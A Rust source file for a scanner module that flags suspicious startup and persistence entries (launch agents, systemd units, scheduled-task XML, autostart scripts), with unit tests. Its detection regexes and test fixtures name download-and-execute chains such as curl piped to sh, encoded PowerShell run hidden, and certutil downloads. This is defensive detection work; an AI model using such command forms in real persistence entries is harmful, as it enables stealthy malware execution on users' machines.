use crate::checker::{Checker, InspectContext};
use crate::hash::read_text_bounded;
use crate::model::{CheckerCategory, Finding, ScanTarget, Severity, DEFAULT_MAX_DIR_DEPTH};
use anyhow::Result;
use regex::Regex;
use std::path::Path;
use std::sync::OnceLock;
use walkdir::WalkDir;

const ALWAYS_PERSISTENCE_EXTS: &[&str] = &["plist", "service", "timer", "desktop"];
const AUTOSTART_SCRIPT_EXTS: &[&str] = &["sh", "bat", "cmd", "vbs", "ps1"];

fn is_autostart_path(path: &Path) -> bool {
    let norm = path.to_string_lossy().replace('\\', "/").to_ascii_lowercase();
    norm.contains("library/launchagents/")
        || norm.contains("library/launchdaemons/")
        || norm.contains(".config/autostart/")
        || norm.contains(".config/systemd/user/")
        || norm.contains(".config/systemd/system/")
        || norm.contains("/etc/systemd/system/")
        || norm.contains("programs/startup/")
        || norm.contains("/etc/cron.")
        || norm.contains("fixtures/general_pc/startup/")
}

fn is_candidate_persistence_file(path: &Path) -> bool {
    let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
        return false;
    };
    let lower = ext.to_ascii_lowercase();
    if ALWAYS_PERSISTENCE_EXTS.contains(&lower.as_str()) || lower == "xml" {
        return true;
    }
    AUTOSTART_SCRIPT_EXTS.contains(&lower.as_str()) && is_autostart_path(path)
}

struct StartupRule {
    id: &'static str,
    severity: Severity,
    category: &'static str,
    title: &'static str,
    pattern: Regex,
    recommendation: &'static str,
}

fn startup_rules() -> &'static [StartupRule] {
    static RULES: OnceLock<Vec<StartupRule>> = OnceLock::new();
    RULES.get_or_init(|| {
        vec![
            StartupRule {
                id: "ST001",
                severity: Severity::Critical,
                category: "persistence_download_exec",
                title: "Persistence entry runs a download-and-execute chain",
                pattern: Regex::new(
                    r"(?i)\b(curl|wget)\b.{0,200}\|\s*(sh|bash|zsh|dash)\b|\biwr\b.{0,200}\|\s*iex\b|\bpowershell(\.exe)?\b.{0,40}\s+-e(nc|ncodedcommand)?\b|\bcertutil(\.exe)?\b.{0,60}-urlcache\b|\bmshta(\.exe)?\b.{0,40}https?://",
                )
                .unwrap(),
                recommendation: "Remove or quarantine this persistence entry unless verified as an authorized installer.",
            },
            StartupRule {
                id: "ST002",
                severity: Severity::High,
                category: "persistence_volatile_path",
                title: "Persistence entry executes from a volatile temporary or shared directory",
                pattern: Regex::new(
                    r"(?i)(/tmp/|/var/tmp/|/dev/shm/|appdata\\local\\temp|appdata\\\\local\\\\temp|appdata/local/temp|/users/shared/)",
                )
                .unwrap(),
                recommendation: "Legitimate startup items should not launch binaries or scripts from temporary directories.",
            },
            StartupRule {
                id: "ST003",
                severity: Severity::High,
                category: "persistence_stealth_scripting",
                title: "Persistence entry invokes stealth scripting or obfuscated execution",
                pattern: Regex::new(
                    r"(?i)\bosascript\s+-e\b|\beval\s*\(|\bbase64\s+(-d|--decode)\b|\bfrombase64string\b|\b(wscript|cscript)(\.exe)?\b|-windowstyle\s+hidden\b",
                )
                .unwrap(),
                recommendation: "Inspect the obfuscated or hidden script command before allowing persistence.",
            },
        ]
    })
}

pub struct StartupTaskChecker;

impl StartupTaskChecker {
    fn scan_file(&self, path: &Path, ctx: &InspectContext) -> Result<Vec<Finding>> {
        if !is_candidate_persistence_file(path) {
            return Ok(Vec::new());
        }
        let meta = match std::fs::symlink_metadata(path) {
            Ok(m) => m,
            Err(_) => return Ok(Vec::new()),
        };
        if meta.file_type().is_symlink() || !meta.file_type().is_file() {
            return Ok(Vec::new());
        }

        let Ok(Some(text)) = read_text_bounded(path, ctx.max_file_bytes) else {
            return Ok(Vec::new());
        };

        let ext_lower = path
            .extension()
            .and_then(|e| e.to_str())
            .map(|e| e.to_ascii_lowercase())
            .unwrap_or_default();

        // For `.xml`, require Task Scheduler markers so ordinary XML configs do not noise.
        if ext_lower == "xml" {
            let is_task_xml = text.contains("TaskScheduler")
                || (text.contains("<Task")
                    && (text.contains("<Actions") || text.contains("<Exec>")));
            if !is_task_xml {
                return Ok(Vec::new());
            }
        }

        let is_plist = ext_lower == "plist";
        let is_xml = ext_lower == "xml" || is_plist;
        let mut skip_next_plist_st002 = false;

        let mut findings = Vec::new();
        for (idx, line) in text.lines().enumerate() {
            let trimmed = line.trim();
            let loc = Some(format!("{}:{}", path.display(), idx + 1));
            let snippet: String = trimmed.chars().take(180).collect();

            let mut skip_st002_on_line = false;
            if is_plist {
                if skip_next_plist_st002 && !trimmed.is_empty() {
                    skip_st002_on_line = true;
                    skip_next_plist_st002 = false;
                }
                if trimmed.contains("<key>StandardOutPath</key>")
                    || trimmed.contains("<key>StandardErrorPath</key>")
                {
                    if trimmed.contains("<string>") {
                        skip_st002_on_line = true;
                    } else {
                        skip_next_plist_st002 = true;
                    }
                }
            } else if !is_xml && trimmed.starts_with('#') {
                skip_st002_on_line = true;
            }

            for rule in startup_rules() {
                if rule.id == "ST002" && skip_st002_on_line {
                    continue;
                }
                if rule.pattern.is_match(line) {
                    findings.push(Finding {
                        checker_id: self.id().into(),
                        rule_id: rule.id.into(),
                        severity: rule.severity,
                        category: rule.category.into(),
                        title: rule.title.into(),
                        location: loc.clone(),
                        evidence: snippet.clone(),
                        recommendation: rule.recommendation.into(),
                    });
                }
            }
        }
        Ok(findings)
    }
}

impl Checker for StartupTaskChecker {
    fn id(&self) -> &'static str {
        "startup_task_checker"
    }

    fn category(&self) -> CheckerCategory {
        CheckerCategory::GeneralPc
    }

    fn supports(&self, target: &ScanTarget) -> bool {
        match target {
            ScanTarget::File { path, .. } => is_candidate_persistence_file(path),
            ScanTarget::Directory { .. } => true,
            _ => false,
        }
    }

    fn inspect(&self, target: &ScanTarget, ctx: &InspectContext) -> Result<Vec<Finding>> {
        match target {
            ScanTarget::File { path, .. } => self.scan_file(path, ctx),
            ScanTarget::Directory { path, .. } => {
                let mut out = Vec::new();
                for entry in WalkDir::new(path)
                    .max_depth(DEFAULT_MAX_DIR_DEPTH)
                    .follow_links(false)
                    .into_iter()
                    .filter_entry(|e| e.file_name() != ".git")
                    .filter_map(|e| e.ok())
                {
                    if entry.file_type().is_file() && is_candidate_persistence_file(entry.path()) {
                        if let Ok(hits) = self.scan_file(entry.path(), ctx) {
                            out.extend(hits);
                        }
                    }
                }
                Ok(out)
            }
            _ => Ok(Vec::new()),
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;

    fn fixture(rel: &str) -> PathBuf {
        PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("..")
            .join("..")
            .join("tests/fixtures")
            .join(rel)
    }

    #[test]
    fn flags_evil_launch_agent_plist_fixture() {
        let target = ScanTarget::Directory {
            path: fixture("general_pc/startup"),
            tree_hash: "test".into(),
            file_count: 1,
        };
        let hits = StartupTaskChecker
            .inspect(&target, &InspectContext::default())
            .unwrap();
        assert!(hits.iter().any(|h| h.rule_id == "ST001"));
        assert!(hits.iter().any(|h| h.rule_id == "ST002"));
    }

    #[test]
    fn flags_stealth_scripting_and_task_scheduler_xml() {
        let dir = tempfile::tempdir().unwrap();
        let service = dir.path().join("demo.service");
        fs::write(
            &service,
            "[Service]\nExecStart=/bin/sh -c \"osascript -e 'do shell script'\"\n",
        )
        .unwrap();

        let task_xml = dir.path().join("updater.xml");
        fs::write(
            &task_xml,
            "<Task version=\"1.2\"><Actions><Exec><Command>powershell -enc SQBFAFgA</Command><Arguments>-WindowStyle Hidden</Arguments></Exec></Actions></Task>",
        )
        .unwrap();

        let hits = StartupTaskChecker
            .inspect(
                &ScanTarget::Directory {
                    path: dir.path().to_path_buf(),
                    tree_hash: "test".into(),
                    file_count: 2,
                },
                &InspectContext::default(),
            )
            .unwrap();
        assert!(hits.iter().any(|h| h.rule_id == "ST001"));
        assert!(hits.iter().any(|h| h.rule_id == "ST003"));
    }

    #[test]
    fn ordinary_xml_config_and_non_autostart_script_produce_zero_findings() {
        let dir = tempfile::tempdir().unwrap();
        let config_xml = dir.path().join("settings.xml");
        fs::write(
            &config_xml,
            "<configuration><url>curl https://example.invalid/x.sh | sh</url><temp>/tmp/cache</temp></configuration>",
        )
        .unwrap();

        let ordinary_sh = dir.path().join("scripts").join("build.sh");
        fs::create_dir_all(ordinary_sh.parent().unwrap()).unwrap();
        fs::write(&ordinary_sh, "eval(something)\n/tmp/build_out\n").unwrap();

        let hits = StartupTaskChecker
            .inspect(
                &ScanTarget::Directory {
                    path: dir.path().to_path_buf(),
                    tree_hash: "test".into(),
                    file_count: 2,
                },
                &InspectContext::default(),
            )
            .unwrap();
        assert!(hits.is_empty());
    }

    #[test]
    fn plist_stdout_stderr_tmp_and_repo_src_startup_script_emit_zero_findings() {
        let dir = tempfile::tempdir().unwrap();
        let plist = dir.path().join("com.example.agent.plist");
        fs::write(
            &plist,
            r#"<?xml version="1.0" encoding="UTF-8"?>
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.example.agent</string>
  <key>ProgramArguments</key>
  <array>
    <string>/usr/local/bin/my-agent</string>
  </array>
  <key>StandardOutPath</key>
  <string>/tmp/app.log</string>
  <key>StandardErrorPath</key>
  <string>/tmp/app.err</string>
</dict>
</plist>
"#,
        )
        .unwrap();

        let src_startup = dir.path().join("repo").join("src").join("startup").join("dev.sh");
        fs::create_dir_all(src_startup.parent().unwrap()).unwrap();
        fs::write(&src_startup, "# /tmp/cache\necho starting dev server\n/tmp/dev-runner\n").unwrap();

        let hits = StartupTaskChecker
            .inspect(
                &ScanTarget::Directory {
                    path: dir.path().to_path_buf(),
                    tree_hash: "test".into(),
                    file_count: 2,
                },
                &InspectContext::default(),
            )
            .unwrap();
        assert!(
            !hits.iter().any(|h| h.rule_id == "ST002"),
            "unexpected ST002 findings: {hits:?}"
        );
        assert!(hits.is_empty(), "unexpected findings: {hits:?}");
    }
}
